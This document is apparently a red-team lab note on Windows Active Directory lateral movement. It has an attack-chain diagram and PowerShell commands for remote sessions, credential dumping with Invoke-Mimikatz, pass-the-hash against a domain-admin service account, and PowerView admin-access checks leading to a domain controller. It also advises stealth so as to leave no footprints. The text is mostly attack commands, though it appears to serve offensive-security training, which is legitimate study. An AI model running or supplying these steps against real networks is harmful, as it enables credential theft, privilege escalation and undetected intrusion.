### Lateral Movement (PS Remoting, WMI, Invoke-Mimikatz)
```mermaid
flowchart LR
    %% Node Styling
    classDef default fill:#1f2937,stroke:#4b5563,stroke-width:2px,color:#fff;
    classDef critical fill:#7f1d1d,stroke:#ef4444,stroke-width:2px,color:#fff;

    A[Reconnaissance] --> B[Enumeration]
    B --> C[Local Privilege Escalation]
    C --> D[Admin Reconnaissance]
    D --> E[Lateral Movement]
    E --> F[Domain Admin]
    F --> G[Cross-Domain]
    G --> H[Persistence]

    %% Apply highlight to critical milestone
    class E critical;
```
> Choose the path that of stealth and leave no footprints behind.

- Three paths of lateral movement: pwsh-remoting, wmi, mimikatz
- winrm: 5985 (http) and 5986(https), avail on `Windows Server 2012` by default

#### PS-Remoting
```sh
$session = New-PSSession -ComputerName appserver -Verbose
Invoke-Command -Session $session -ScriptBlock{whoami; ipconfig} -Verbose
Enter-PSSession -Session $session -Verbose
```
- Enum the session
```sh
klist 
#check for kerberos tickets tied to the session
#invoke-mimikatz and extract creds
Invoke-Mimikatz -DumpCreds -Verbose
Invoke-Mimikatz -ComputerName app_svc -Verbose
net user app_svc/domain 
#app svc is part of domain admins
#PTH on app_svc and escalate
```

- Escalation results
```sh
..\PowerView.ps1
Invoke-CheckLocalAdminAccess -Verbose #returns true
Invoke-CheckLocalAdminAccess -ComputerName DC01.cyberwarfare.corp -Verbose #returns true
```

- Now use powershell remoting to move to `DC01.cyberwarfare.corp`
